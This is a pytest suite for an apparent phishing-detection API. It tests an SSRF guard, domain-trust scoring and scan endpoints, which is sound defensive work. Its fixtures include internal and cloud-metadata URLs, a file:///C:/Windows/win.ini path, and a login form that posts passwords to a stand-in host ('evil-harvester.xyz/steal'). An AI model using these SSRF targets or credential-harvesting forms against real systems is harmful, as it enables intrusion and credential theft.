"""Automated test suite for PhishGuard Hybrid AI security, domain intel, engine, and FastAPI routes."""

from __future__ import annotations

import base64
import io

import pytest
from fastapi.testclient import TestClient
from PIL import Image

from api.main import app
from inference.domain_intel import analyze_domain_signals, registrable_domain
from inference.live_fetcher import validate_public_url

client = TestClient(app)


def _tiny_png_b64() -> str:
    buf = io.BytesIO()
    Image.new("RGB", (64, 64), color=(240, 240, 240)).save(buf, format="PNG")
    return base64.b64encode(buf.getvalue()).decode("ascii")


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://127.0.0.1:8000/health",
        "http://localhost/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://192.168.1.1/",
        "http://10.0.0.1/",
        "file:///C:/Windows/win.ini",
    ],
)
def test_ssrf_guard_blocks_non_public_targets(bad_url: str) -> None:
    with pytest.raises(ValueError):
        validate_public_url(bad_url)
    r = client.post("/scan-url", json={"url": bad_url})
    assert r.status_code == 400


def test_domain_intel_restricted_tlds_and_exfiltration() -> None:
    assert registrable_domain("retailnetbanking.icici.bank.in") == "icici.bank.in"
    assert registrable_domain("gurugramuniversity.ac.in") == "gurugramuniversity.ac.in"

    clean = analyze_domain_signals("https://retailnetbanking.icici.bank.in/login-page", "<form action='/login'></form>")
    assert clean["logit_adjustment"] < 0
    assert any("restricted_verified_tld" in n for n in clean["notes"])

    # Compromised institutional page submitting credentials externally must NOT get a trust discount
    exfil = analyze_domain_signals(
        "https://portal.example.ac.in/login",
        '<form action="//evil-harvester.xyz/steal"><input type="password"></form>',
    )
    assert exfil["external_form_action"] is True
    assert exfil["logit_adjustment"] > 0

    # Brand-vs-domain impersonation check
    impersonation = analyze_domain_signals(
        "https://secure-update-account.xyz/auth",
        '<html><head><title>PayPal Sign In</title></head><body><input type="password"></body></html>',
    )
    assert impersonation["brand_mismatch"] == "paypal"
    assert impersonation["logit_adjustment"] > 0


def test_health_endpoint() -> None:
    r = client.get("/health")
    assert r.status_code == 200
    body = r.json()
    assert body["status"] == "ok"
    assert body["fusion_config_loaded"] is True


def test_scan_validation_errors() -> None:
    assert client.post("/scan", json={}).status_code == 400
    assert client.post("/scan", json={"screenshot_b64": "not-valid-base64!!!"}).status_code == 400


def test_scan_url_text_and_image_modalities() -> None:
    r_url = client.post("/scan", json={"url": "https://www.google.com/"})
    assert r_url.status_code == 200
    d_url = r_url.json()
    assert d_url["verdict"] in ("LEGITIMATE", "SUSPICIOUS", "PHISHING")
    assert "raw_model_probability" in d_url
    assert isinstance(d_url["risk_summary"], str) and len(d_url["risk_summary"]) > 10

    r_img = client.post("/scan", json={"url": "https://www.hdfc.bank.in/", "screenshot_b64": _tiny_png_b64()})
    assert r_img.status_code == 200
    assert set(r_img.json()["modalities_used"]) == {"url", "vision"}
